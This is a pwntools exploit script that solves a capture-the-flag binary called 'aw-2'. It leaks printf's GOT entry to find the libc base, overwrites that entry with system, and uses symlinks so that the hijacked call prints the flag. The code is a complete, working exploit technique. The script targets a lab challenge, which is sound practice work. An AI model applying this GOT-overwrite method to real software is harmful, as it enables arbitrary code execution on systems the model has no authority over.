from pwn import *
import os, re

elf = ELF('./aw-2')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

# symbolic links to read the flag
if not os.path.exists('./Writing'):
    os.symlink('/bin/cat', './Writing')
if not os.path.exists('%lu'):
    os.symlink('flag', '%lu')

# GOT entry for printf
printf_got = elf.got['printf']

io = elf.process(env={"PATH" : ".:" + os.environ["PATH"]})

# arbitrary read
io.sendlineafter(b"decimal)?", b"8")
io.sendlineafter(b"0xffffde01)?", hex(printf_got).encode())

# start the leak
io.recvuntil(b"from 0x")
io.recvline()
leak = u64(io.recv(8))

# calculate libc base form the leak
libc_base = leak - libc.symbols['printf']

# calculated address using the offset
system = libc_base + libc.symbols['system']

# arbitrary write
io.sendlineafter(b"bytes)?", b"8")
io.sendlineafter(b"0xffffde01)?", hex(printf_got).encode())
io.send(p64(system))

sleep(0.5)
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
